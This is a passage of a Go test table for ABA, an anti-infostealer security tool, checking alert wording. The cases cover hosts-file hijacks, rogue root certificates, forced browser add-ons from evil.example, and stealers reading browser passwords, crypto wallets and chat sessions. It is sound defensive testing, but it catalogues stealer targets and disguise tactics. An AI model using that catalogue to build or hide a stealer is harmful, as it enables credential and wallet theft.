	}, StyleNote, "Your microphone turned on", "An app is using the microphone.", "", []string{"details"}},
	{"SSH sign-in", func() *alerts.Alert {
		return &alerts.Alert{ID: caseID, Kind: alerts.KindPrivacy, Tier: config.TierWarn, Status: "noted", Title: "Someone signed in over SSH from 192.168.1.20", Privacy: &alerts.Privacy{What: "ssh", App: "SSH", Detail: "192.168.1.20"}}
	}, StyleWarn, "Someone connected remotely", "Someone signed in to this device over SSH. If it isn't you, cut the internet in ABA.", "From 192.168.1.20", []string{"details"}},
	{"proxy set", func() *alerts.Alert {
		return &alerts.Alert{ID: caseID, Kind: alerts.KindPrivacy, Tier: config.TierWarn, Status: "noted", Title: "A proxy was set", Privacy: &alerts.Privacy{What: "proxy", Detail: "127.0.0.1:8080"}}
	}, StyleWarn, "Network settings changed", "A proxy was set: 127.0.0.1:8080. Your browsing can go through it.", "If you didn't change it, have a look in ABA.", []string{"details"}},
	{"DNS set", func() *alerts.Alert {
		return &alerts.Alert{ID: caseID, Kind: alerts.KindPrivacy, Tier: config.TierWarn, Status: "noted", Title: "New DNS servers", Privacy: &alerts.Privacy{What: "dns", Detail: "45.9.1.1"}}
	}, StyleWarn, "Network settings changed", "New DNS servers were set: 45.9.1.1.", "If you didn't change it, have a look in ABA.", []string{"details"}},
	{"hosts file", func() *alerts.Alert {
		return &alerts.Alert{ID: caseID, Kind: alerts.KindPrivacy, Tier: config.TierWarn, Status: "noted", Title: "The hosts file changed", Privacy: &alerts.Privacy{What: "hosts", Detail: "6.6.6.6 bank.example"}}
	}, StyleWarn, "Network settings changed", "The hosts file got new entries: 6.6.6.6 bank.example.", "If you didn't change it, have a look in ABA.", []string{"details"}},
	{"root certificate", func() *alerts.Alert {
		return &alerts.Alert{ID: caseID, Kind: alerts.KindPrivacy, Tier: config.TierWarn, Status: "noted", Title: "A root certificate was added", Privacy: &alerts.Privacy{What: "cert", Detail: "Evil Proxy CA"}}
	}, StyleWarn, "Network settings changed", "A new trusted root certificate was added: Evil Proxy CA. It can be used to read your secure connections.", "If you didn't change it, have a look in ABA.", []string{"details"}},
	{"new startup item", func() *alerts.Alert {
		return &alerts.Alert{ID: caseID, Kind: alerts.KindPrivacy, Tier: config.TierWarn, Status: "noted", Title: "Updater added itself to startup", Privacy: &alerts.Privacy{What: "startup", App: "Updater", Detail: "upd.exe"}}
	}, StyleWarn, "Something new starts by itself", "Updater added itself to what starts with this computer: upd.exe.", "If you didn't add it, have a look in ABA's Startup screen.", []string{"details"}},
	{"forced add-on from elsewhere", func() *alerts.Alert {
		return &alerts.Alert{ID: caseID, Kind: alerts.KindPrivacy, Tier: config.TierWarn, Status: "noted", Title: "Google Chrome: Coupon Helper was forced onto Google Chrome", Privacy: &alerts.Privacy{What: "extension", App: "Google Chrome: Coupon Helper", Detail: "evil.example"}}
	}, StyleWarn, "A browser add-on was forced on", "Google Chrome: Coupon Helper was forced onto your browser by a policy: you can't remove it there.", "It doesn't come from the browser's own store but from evil.example. Have a look in ABA's Startup screen.", []string{"details"}},
	{"forced add-on from the store", func() *alerts.Alert {
		return &alerts.Alert{ID: caseID, Kind: alerts.KindPrivacy, Tier: config.TierWarn, Status: "noted", Title: "Firefox: Helper was forced onto Firefox", Privacy: &alerts.Privacy{What: "extension", App: "Firefox: Helper"}}
	}, StyleWarn, "A browser add-on was forced on", "Firefox: Helper was forced onto your browser by a policy: you can't remove it there.", "It's from the browser's own store. If you didn't add it, have a look in ABA's Startup screen.", []string{"details"}},
	{"VPN connected", func() *alerts.Alert {
		return &alerts.Alert{ID: caseID, Kind: alerts.KindPrivacy, Tier: config.TierInfo, Status: "noted", Title: "A VPN connected", Privacy: &alerts.Privacy{What: "vpn", Detail: "ProtonVPN"}}
	}, StyleNote, "A VPN connected", "ProtonVPN is connected. Nothing to do if it's yours.", "", []string{"details"}},
	{"untrusted program read a bait", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierCritical, gameExe, unsigned, browsers, freeze), func(a *alerts.Alert) {
			a.Instant, a.Verdict.Untrusted = true, &classify.UntrustedMark{Folder: `D:\Games\Cracked`}
		})
	}, StyleStopped, "Stealer stopped", "Game.exe tried to read your saved browser passwords. ABA froze it instantly.", "It runs from a folder you marked untrusted.", []string{"malware", "mine", "details"}},
	{"A risky domain was blocked", func() *alerts.Alert {
		return caught(alerts.KindDNSBlock, config.TierCritical, gameExe, unsigned, alerts.BaitHit{ID: "netshield", Name: "risk.example", Access: "netshield"}, freeze)
	}, StyleStopped, "Suspicious program stopped", "NetShield blocked a risky site requested by Game.exe. ABA froze it.", "Not signed by any publisher, like most stealers.", []string{"malware", "mine", "details"}},
	{"untrusted program went online through PowerShell", func() *alerts.Alert {
		return with(caught(alerts.KindOnline, config.TierCritical, gameExe, unsigned, alerts.BaitHit{ID: "untrusted-online", Name: "through powershell.exe", Access: "online"}, freeze), func(a *alerts.Alert) {
			a.Verdict.Untrusted = &classify.UntrustedMark{Folder: `D:\Games\Cracked`}
		})
	}, StyleStopped, "Untrusted program stopped", "Game.exe tried to go online through powershell.exe. ABA froze it.", "It runs from a folder you marked untrusted.", []string{"malware", "mine", "details"}},
	{"untrusted program went online", func() *alerts.Alert {
		return with(caught(alerts.KindOnline, config.TierCritical, gameExe, unsigned, alerts.BaitHit{ID: "untrusted-online", Name: "the internet", Access: "online"}, freeze), func(a *alerts.Alert) {
			a.Verdict.Untrusted = &classify.UntrustedMark{Folder: `D:\Games\Cracked`}
		})
	}, StyleStopped, "Untrusted program stopped", "Game.exe tried to go online. ABA froze it.", "It runs from a folder you marked untrusted.", []string{"malware", "mine", "details"}},
	{"untrusted program added a Run key", func() *alerts.Alert {
		return with(caught(alerts.KindAutostart, config.TierCritical, gameExe, unsigned, alerts.BaitHit{ID: "untrusted-startup", Name: "GameHelper", Access: "autostart"}, freeze), func(a *alerts.Alert) {
			a.Verdict.Untrusted = &classify.UntrustedMark{Folder: `D:\Games\Cracked`}
			a.Startup = &alerts.Startup{ID: "run:hkcu:GameHelper", Name: "GameHelper", Off: true}
		})
	}, StyleStopped, "Untrusted program stopped", "Game.exe tried to make itself start with this computer. ABA froze it and switched off what it added.", "It runs from a folder you marked untrusted.", []string{"malware", "mine", "details"}},
	{"installed-software place: posed as a system program", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierCritical, `C:\\Program Files (x86)\\Mozilla Maintenance Service\\explorer.exe`, unsigned, browsers, freeze), func(a *alerts.Alert) {
			a.Instant, a.Verdict.Installed = true, &classify.InstallMark{Why: "posed", Folder: `C:\\Program Files (x86)\\Mozilla Maintenance Service`, Posed: "explorer.exe"}
		})
	}, StyleStopped, "Stealer stopped", "explorer.exe tried to read your saved browser passwords. ABA froze it instantly.", "It’s named like a program of the system’s own, outside the folder that program lives in: a disguise stealers use.", []string{"malware", "mine", "details"}},
	{"installed-software place: started by an unvouched program", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierCritical, `C:\\Program Files (x86)\\Mozilla Maintenance Service\\mmsupd.exe`, unsigned, browsers, freeze), func(a *alerts.Alert) {
			a.Instant, a.Verdict.Installed = true, &classify.InstallMark{Why: "started", Folder: `C:\\Program Files (x86)\\Mozilla Maintenance Service`, By: "setup.exe", ByWhere: "downloads", ByExited: true}
		})
	}, StyleStopped, "Stealer stopped", "mmsupd.exe tried to read your saved browser passwords. ABA froze it instantly.", "It sits among installed programs, but a program nobody vouches for started it. Stealers given admin rights hide there.", []string{"malware", "mine", "details"}},
	{"installed-software place: in another product's folder", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierCritical, `C:\\Program Files (x86)\\Mozilla Maintenance Service\\mmsupd.exe`, unsigned, browsers, freeze), func(a *alerts.Alert) {
			a.Instant, a.Verdict.Installed = true, &classify.InstallMark{Why: "foreign", Folder: `C:\\Program Files (x86)\\Mozilla Maintenance Service`, Owner: "Mozilla Corporation", Age: time.Hour}
		})
	}, StyleStopped, "Stealer stopped", "mmsupd.exe tried to read your saved browser passwords. ABA froze it instantly.", "It hides in another product’s folder without that product’s signature.", []string{"malware", "mine", "details"}},
	{"installed-software place: arrived lately", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierCritical, `C:\\Program Files\\ABA Check\\abacheck.exe`, unsigned, browsers, freeze), func(a *alerts.Alert) {
			a.Instant, a.Verdict.Installed = true, &classify.InstallMark{Why: "new", Folder: `C:\\Program Files\\ABA Check`, Age: 3 * time.Minute}
		})
	}, StyleStopped, "Stealer stopped", "abacheck.exe tried to read your saved browser passwords. ABA froze it instantly.", "It arrived among installed programs lately, and no installer put it there.", []string{"malware", "mine", "details"}},
	{"fingerprint lookup says known malware", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierCritical, `C:\\Program Files\\ABA Check\\abacheck.exe`, unsigned, browsers, freeze), func(a *alerts.Alert) {
			a.Instant, a.Verdict.Known = true, "Team Cymru: 60% of antivirus engines"
		})
	}, StyleStopped, "Stealer stopped", "abacheck.exe tried to read your saved browser passwords. ABA froze it instantly.", "Fingerprint lookups know this file as malware.", []string{"malware", "mine", "details"}},
	{"kept offline (blocked up front)", func() *alerts.Alert {
		return &alerts.Alert{ID: caseID, Kind: alerts.KindOffline, Tier: config.TierInfo, Status: "noted", Process: &alerts.Process{Image: gameExe},
			Offline: &alerts.Offline{Program: gameExe, Folder: `D:\Games\Cracked`, UpFront: true}}
	}, StyleNote, "Folder internet restriction", "ABA was asked to restrict connections for Game.exe from an untrusted folder.", "This computer supports blocking before a connection. Individual connections may still get through.", []string{"details"}},
	{"kept offline (watched, macOS)", func() *alerts.Alert {
		return &alerts.Alert{ID: caseID, Kind: alerts.KindOffline, Tier: config.TierInfo, Status: "noted", Process: &alerts.Process{Image: "/Users/you/Games/Cracked/Game"},
			Offline: &alerts.Offline{Program: "/Users/you/Games/Cracked/Game", Folder: "/Users/you/Games/Cracked"}}
	}, StyleNote, "Folder internet restriction", "ABA was asked to restrict connections for Game from an untrusted folder.", "Can stop a program after it connects. Data may already have left.", []string{"details"}},
	{"a program whose signature was cancelled by its issuer", func() *alerts.Alert {
		sig := provenance.Result{Signed: true, Signer: "Contoso Ltd", Revoked: true, Error: provenance.RevokedError}
		return with(caught(alerts.KindRead, config.TierCritical, `C:\ProgramData\cnt\Updater.exe`, sig, browsers, freeze), func(a *alerts.Alert) { a.Instant = true })
	}, StyleStopped, "Stealer stopped", "Updater.exe tried to read your saved browser passwords. ABA froze it instantly.", "Its signature was cancelled by the issuer, so nobody vouches for it any more.", []string{"malware", "mine", "details"}},

	// Your real data, not a bait ("Protect my real data"): what of whose it
	// read, never "one of ABA's baits" (Windows pass 2026-12-10, step 8).
	{"real data: a wallet add-on in Chrome, then Firefox (the standard level)", func() *alerts.Alert {
		return realCatch(config.TierCritical, `C:\Users\you\Downloads\viewer.exe`, unsigned, "your Firefox", []classify.RealApp{{App: "Phantom", Kind: "wallet", In: "Chrome"}},
			classify.RealMark{App: "Firefox", Kind: "browser"}, freeze, cutNet)
	}, StyleStopped, "Stealer stopped", "viewer.exe read your real Phantom wallet (in Chrome) and Firefox passwords and cookies. ABA froze it and cut its internet.", "Unknown program from your Downloads folder, typical of stealers.", []string{"malware", "mine", "details"}},
	{"real data: every read, installed software only told", func() *alerts.Alert {
		return realCatch(config.TierWarn, `C:\Program Files\Contoso\sync.exe`, signedCo, "your Chrome", nil, classify.RealMark{App: "Chrome", Kind: "browser"})
	}, StyleWarn, "Possible stealer", "sync.exe read your real Chrome passwords and cookies. If it isn't yours, check it in ABA.", "Signed by Contoso Ltd.", []string{"mine", "details"}},
	{"real data: three apps, and a bait too", func() *alerts.Alert {
		return with(realCatch(config.TierCritical, tempExe, unsigned, "your Discord token store", []classify.RealApp{{App: "Exodus", Kind: "wallet"}, {App: "Telegram", Kind: "session"}},
			classify.RealMark{App: "Discord", Kind: "session"}, freeze), func(a *alerts.Alert) { a.Baits = append(a.Baits, browsers) })
	}, StyleStopped, "Stealer stopped", "aba-test-9b05….exe read your real Exodus wallet, Telegram login and more. It also tried to read one of ABA's baits. ABA froze it.", "Unknown program from a Temp folder, typical of stealers.", []string{"malware", "mine", "details"}},
	{"real data: the system's password store, then a wallet in Brave (macOS)", func() *alerts.Alert {
		return realCatch(config.TierCritical, "/Users/you/Downloads/viewer", unsigned, "your Phantom wallet (in Brave)", []classify.RealApp{{App: "Keychain", Kind: "keys"}},
			classify.RealMark{App: "Phantom", Kind: "wallet", In: "Brave"}, freeze, cutNet)
	}, StyleStopped, "Stealer stopped", "viewer read your real Keychain data and Phantom wallet (in Brave). ABA froze it and cut its internet.", "Unknown program from your Downloads folder, typical of stealers.", []string{"malware", "mine", "details"}},
	{"real data: a chat login, then a wallet app (Linux)", func() *alerts.Alert {
		return realCatch(config.TierCritical, "/tmp/.x/grab", unsigned, "your Exodus wallet", []classify.RealApp{{App: "Discord", Kind: "session"}},
			classify.RealMark{App: "Exodus", Kind: "wallet"}, freeze, kill)
	}, StyleStopped, "Stealer stopped", "grab read your real Discord login and Exodus wallet. ABA ended it.", "Unknown program from a Temp folder, typical of stealers.", []string{"mine", "details"}},
	{"real data: a browser, then the system's password store, not frozen", func() *alerts.Alert {
		return realCatch(config.TierCritical, dlExe, unsigned, "your Credential Manager", []classify.RealApp{{App: "Edge", Kind: "browser"}},
			classify.RealMark{App: "Credential Manager", Kind: "keys"})
	}, StyleDanger, "Likely stealer", "FreeRobux.exe read your real Edge passwords and cookies and Credential Manager data. Open ABA to decide what to do.", "Unknown program from your Downloads folder, typical of stealers.", []string{"mine", "details"}},
	{"real data: a wallet add-on in Opera, said alone (every read)", func() *alerts.Alert {
		return realCatch(config.TierCritical, dlExe, unsigned, "your Phantom wallet (in Opera)", nil, classify.RealMark{App: "MetaMask", Kind: "wallet", In: "Opera"}, freeze)
	}, StyleStopped, "Stealer stopped", "FreeRobux.exe read your real MetaMask wallet (in Opera). ABA froze it.", "Unknown program from your Downloads folder, typical of stealers.", []string{"malware", "mine", "details"}},
	{"real data: a session, then a wallet add-on (every read)", func() *alerts.Alert {
		return realCatch(config.TierCritical, dlExe, unsigned, "your Exodus wallet", []classify.RealApp{{App: "Chrome", Kind: "browser"}},
			classify.RealMark{App: "Telegram", Kind: "session"}, freeze)
	}, StyleStopped, "Stealer stopped", "FreeRobux.exe read your real Chrome passwords and cookies and Telegram login. ABA froze it.", "Unknown program from your Downloads folder, typical of stealers.", []string{"malware", "mine", "details"}},
	{"real data: an app's own data, then a wallet app", func() *alerts.Alert {
		return realCatch(config.TierCritical, dlExe, unsigned, "your Exodus wallet", []classify.RealApp{{App: "Session", Kind: "keys"}},
			classify.RealMark{App: "Exodus", Kind: "wallet"}, freeze)
	}, StyleStopped, "Stealer stopped", "FreeRobux.exe read your real Session data and Exodus wallet. ABA froze it.", "Unknown program from your Downloads folder, typical of stealers.", []string{"malware", "mine", "details"}},
	{"real data: a wallet add-on in Edge, then another browser's", func() *alerts.Alert {
		return realCatch(config.TierCritical, dlExe, unsigned, "your Rabby wallet (in Brave)", []classify.RealApp{{App: "Rabby", Kind: "wallet", In: "Edge"}},
			classify.RealMark{App: "Rabby", Kind: "wallet", In: "Brave"}, freeze)
	}, StyleStopped, "Stealer stopped", "FreeRobux.exe read your real Rabby wallet (in Edge) and Rabby wallet (in Brave). ABA froze it.", "Unknown program from your Downloads folder, typical of stealers.", []string{"malware", "mine", "details"}},
}

// realCatch is a catch for your real data (engine's realVerdict): its line
// is the RealData "bait" (named), its verdict what of whose it read.
func realCatch(tier config.Tier, image string, sig provenance.Result, name string, also []classify.RealApp, m classify.RealMark, acts ...config.Action) *alerts.Alert {
	a := caught(alerts.KindRead, tier, image, sig, alerts.BaitHit{ID: config.RealDataBait, Name: name, Access: "read"}, acts...)
	m.Also = also
	a.Verdict.RealData = &m
	return a
}
